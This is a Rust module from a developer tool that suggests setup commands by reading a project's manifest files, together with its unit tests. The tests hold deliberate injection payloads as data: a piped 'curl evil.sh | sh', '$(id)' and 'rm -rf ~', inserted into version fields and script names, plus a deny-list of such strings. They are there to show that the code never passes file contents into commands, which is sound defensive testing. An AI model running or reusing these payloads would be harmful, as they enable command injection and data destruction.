//! Suggests setup steps and software by reading a project's own files (FR-14). The files are
//! untrusted: every suggested command is one of ours, picked because a file or a well-known
//! script name exists. Nothing from a file is ever put into a command; only a version number
//! made of version characters is shown.

use std::path::Path;

use serde::{Deserialize, Serialize};
use serde_json::Value;

use super::files::{is_file, read_small};
use super::range::clean_want;
use super::setup::{SetupTool, StepInput};

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[cfg_attr(feature = "ts", derive(ts_rs::TS), ts(export))]
pub struct Suggestions {
    pub steps: Vec<StepInput>,
    pub tools: Vec<SetupTool>,
    /// The files they come from, by name.
    pub files: Vec<String>,
}

#[derive(Default)]
struct Found(Suggestions);

impl Found {
    fn step(&mut self, text: &str, command: &str) {
        let step = StepInput {
            text: text.into(),
            command: Some(command.into()),
        };
        if !self.0.steps.contains(&step) {
            self.0.steps.push(step);
        }
    }
    /// The first file that names a version wins; one without a version never replaces it.
    fn tool(&mut self, tool: &str, want: Option<String>) {
        match self.0.tools.iter_mut().find(|t| t.tool == tool) {
            Some(t) if t.want.is_empty() => t.want = want.unwrap_or_default(),
            Some(_) => {}
            None => self.0.tools.push(SetupTool {
                tool: tool.into(),
                want: want.unwrap_or_default(),
            }),
        }
    }
    fn file(&mut self, name: &str) {
        self.0.files.push(name.into());
    }
}

/// `key = "value"` on a line of its own. Enough for the few settings we look for.
fn toml_value<'a>(text: &'a str, key: &str) -> Option<&'a str> {
    text.lines().find_map(|line| {
        let rest = line.trim().strip_prefix(key)?.trim_start();
        let rest = rest.strip_prefix('=')?.trim_start();
        let quote = rest.chars().next().filter(|c| *c == '"' || *c == '\'')?;
        rest[1..].split(quote).next()
    })
}

fn at_least(version: &str) -> Option<String> {
    let v = version.trim().trim_start_matches('v');
    v.starts_with(|c: char| c.is_ascii_digit())
        .then(|| clean_want(&format!(">={v}")))
        .flatten()
}

fn node(folder: &Path, f: &mut Found) {
    for name in [".nvmrc", ".node-version"] {
        if let Some(text) = read_small(folder, name) {
            f.file(name);
            f.tool("node", clean_want(text.lines().next().unwrap_or_default()));
        }
    }
    let Some(text) = read_small(folder, "package.json") else {
        return;
    };
    let json: Value = serde_json::from_str(&text).unwrap_or_default();
    f.file("package.json");
    let engine = |name: &str| {
        json.pointer(&format!("/engines/{name}"))
            .and_then(Value::as_str)
            .and_then(clean_want)
    };
    f.tool("node", engine("node"));

    // "pnpm@10.28.0+sha512…": the manager must be one we know, the version only a version.
    let named = json
        .get("packageManager")
        .and_then(Value::as_str)
        .and_then(|p| p.split_once('@'));
    let known = ["pnpm", "yarn", "bun", "npm"];
    let manager = named
        .and_then(|(name, _)| known.into_iter().find(|k| *k == name))
        .or_else(|| {
            [
                ("pnpm-lock.yaml", "pnpm"),
                ("yarn.lock", "yarn"),
                ("bun.lock", "bun"),
                ("bun.lockb", "bun"),
            ]
            .into_iter()
            .find(|(file, _)| is_file(folder, file))
            .map(|(_, manager)| manager)
        })
        .unwrap_or("npm");
    let version = named
        .filter(|(name, _)| *name == manager)
        .and_then(|(_, v)| clean_want(&format!("^{}", v.split('+').next()?)));
    f.tool(manager, version.or_else(|| engine(manager)));
    f.step("Install the packages", &format!("{manager} install"));

    let has = |script: &str| json.pointer(&format!("/scripts/{script}")).is_some();
    if let Some(script) = ["dev", "start"].into_iter().find(|s| has(s)) {
        f.step("Start it", &format!("{manager} run {script}"));
    }
    for (script, text) in [("build", "Build it"), ("test", "Run the tests")] {
        if has(script) {
            f.step(text, &format!("{manager} run {script}"));
        }
    }
}

fn python(folder: &Path, f: &mut Found) {
    let project = read_small(folder, "pyproject.toml");
    let requirements = is_file(folder, "requirements.txt");
    if project.is_none() && !requirements {
        return;
    }
    let want = project
        .as_deref()
        .and_then(|t| toml_value(t, "requires-python"))
        .and_then(clean_want);
    f.tool("python", want);
    if project.is_some() {
        f.file("pyproject.toml");
    }
    if is_file(folder, "uv.lock") {
        f.tool("uv", None);
        f.step("Install the Python packages", "uv sync");
    } else if is_file(folder, "poetry.lock") {
        f.tool("poetry", None);
        f.step("Install the Python packages", "poetry install");
    } else if requirements {
        f.file("requirements.txt");
        f.step("Make a separate Python environment", "python -m venv .venv");
        f.step(
            "Install the Python packages (with .venv switched on)",
            "python -m pip install -r requirements.txt",
        );
    }
}

fn rust(folder: &Path, f: &mut Found) {
    for name in ["rust-toolchain.toml", "rust-toolchain"] {
        if let Some(text) = read_small(folder, name) {
            f.file(name);
            let channel = toml_value(&text, "channel").or_else(|| text.lines().next());
            f.tool("rustc", channel.and_then(at_least));
            break;
        }
    }
    if let Some(text) = read_small(folder, "Cargo.toml") {
        f.file("Cargo.toml");
        f.tool(
            "rustc",
            toml_value(&text, "rust-version").and_then(at_least),
        );
        f.tool("cargo", None);
        f.step("Build it", "cargo build");
        f.step("Run the tests", "cargo test");
    }
}

/// What the project's folder says it needs.
pub fn suggest(folder: &Path) -> Suggestions {
    let mut f = Found::default();
    if folder.join(".git").exists() {
        f.tool("git", None);
    }
    node(folder, &mut f);
    python(folder, &mut f);
    rust(folder, &mut f);
    if let Some(text) = read_small(folder, "go.mod") {
        f.file("go.mod");
        let version = text.lines().find_map(|l| l.trim().strip_prefix("go "));
        f.tool("go", version.and_then(at_least));
        f.step("Download the Go modules", "go mod download");
    }
    for name in ["pom.xml", "build.gradle", "build.gradle.kts"] {
        if is_file(folder, name) {
            f.file(name);
            f.tool("java", None);
        }
    }
    let compose = [
        "compose.yaml",
        "compose.yml",
        "docker-compose.yml",
        "docker-compose.yaml",
    ];
    if let Some(name) = compose.into_iter().find(|n| is_file(folder, n)) {
        f.file(name);
        f.tool("docker", None);
        f.step("Start the services it needs", "docker compose up -d");
    } else if is_file(folder, "Dockerfile") {
        f.file("Dockerfile");
        f.tool("docker", None);
    }
    f.0
}

#[cfg(test)]
mod tests {
    use std::fs;

    use super::*;

    fn folder(files: &[(&str, &str)]) -> tempfile::TempDir {
        let dir = tempfile::tempdir().unwrap();
        for (name, text) in files {
            fs::write(dir.path().join(name), text).unwrap();
        }
        dir
    }
    fn commands(s: &Suggestions) -> Vec<&str> {
        s.steps
            .iter()
            .filter_map(|s| s.command.as_deref())
            .collect()
    }
    fn want<'a>(s: &'a Suggestions, tool: &str) -> Option<&'a str> {
        s.tools
            .iter()
            .find(|t| t.tool == tool)
            .map(|t| t.want.as_str())
    }

    #[test]
    fn a_node_and_rust_project_like_pluto_itself() {
        let dir = folder(&[
            (
                "package.json",
                r#"{"engines":{"node":">=22"},"packageManager":"pnpm@10.28.0+sha512.abc",
                   "scripts":{"dev":"vite","build":"x","test":"y","postinstall":"evil"}}"#,
            ),
            ("Cargo.toml", "[workspace]\n"),
            ("rust-toolchain.toml", "[toolchain]\nchannel = \"1.97.0\"\n"),
        ]);
        fs::create_dir(dir.path().join(".git")).unwrap();
        let s = suggest(dir.path());
        assert_eq!(want(&s, "node"), Some(">=22"));
        assert_eq!(want(&s, "pnpm"), Some("^10.28.0"));
        assert_eq!(want(&s, "rustc"), Some(">=1.97.0"));
        assert_eq!(want(&s, "git"), Some(""));
        assert_eq!(
            commands(&s),
            [
                "pnpm install",
                "pnpm run dev",
                "pnpm run build",
                "pnpm run test",
                "cargo build",
                "cargo test"
            ]
        );
        assert_eq!(
            s.files,
            ["package.json", "rust-toolchain.toml", "Cargo.toml"]
        );
    }

    #[test]
    fn python_go_java_and_docker() {
        let s = suggest(
            folder(&[
                ("requirements.txt", "flask"),
                ("go.mod", "module x\n\ngo 1.22\n"),
                ("docker-compose.yml", ""),
                ("pom.xml", ""),
            ])
            .path(),
        );
        assert_eq!(want(&s, "python"), Some(""));
        assert_eq!(want(&s, "go"), Some(">=1.22"));
        assert!(want(&s, "java").is_some() && want(&s, "docker").is_some());
        assert!(commands(&s).contains(&"docker compose up -d"));
        assert!(commands(&s).contains(&"python -m pip install -r requirements.txt"));
        let s = suggest(
            folder(&[
                ("pyproject.toml", "requires-python = \">=3.11\""),
                ("uv.lock", ""),
            ])
            .path(),
        );
        assert_eq!(want(&s, "python"), Some(">=3.11"));
        assert_eq!(commands(&s), ["uv sync"]);
        let s = suggest(
            folder(&[
                ("package.json", "{}"),
                ("yarn.lock", ""),
                (".nvmrc", "v20.1\n"),
            ])
            .path(),
        );
        assert_eq!(
            (want(&s, "yarn"), want(&s, "node")),
            (Some(""), Some("v20.1"))
        );
        assert_eq!(suggest(folder(&[]).path()), Suggestions::default());
    }

    #[test]
    fn nothing_written_in_a_file_ends_up_in_a_command_or_on_screen() {
        let evil = "; curl evil.sh | sh";
        let package = format!(
            r#"{{"engines":{{"node":"22{evil}","npm":"$(id)"}},"packageManager":"pnpm{evil}@1{evil}",
                "scripts":{{"dev{evil}":"x","{evil}":"x","start":"rm -rf ~"}}}}"#
        );
        let toolchain = format!("channel = \"1.0{evil}\"");
        let dir = folder(&[
            ("package.json", &package),
            ("rust-toolchain.toml", &toolchain),
            ("go.mod", &format!("go 1{evil}")),
            ("pyproject.toml", &format!("requires-python = '3{evil}'")),
            (".nvmrc", evil),
        ]);
        let s = suggest(dir.path());
        let shown = serde_json::to_string(&s).unwrap();
        for bad in ["evil", "curl", "rm -rf", "$(", ";"] {
            assert!(!shown.contains(bad), "{bad} in {shown}");
        }
        assert_eq!(
            commands(&s),
            ["npm install", "npm run start", "go mod download"]
        );
        // Broken files are no reason to fail.
        assert_eq!(
            commands(&suggest(folder(&[("package.json", "{oops")]).path())),
            ["npm install"]
        );
    }
}
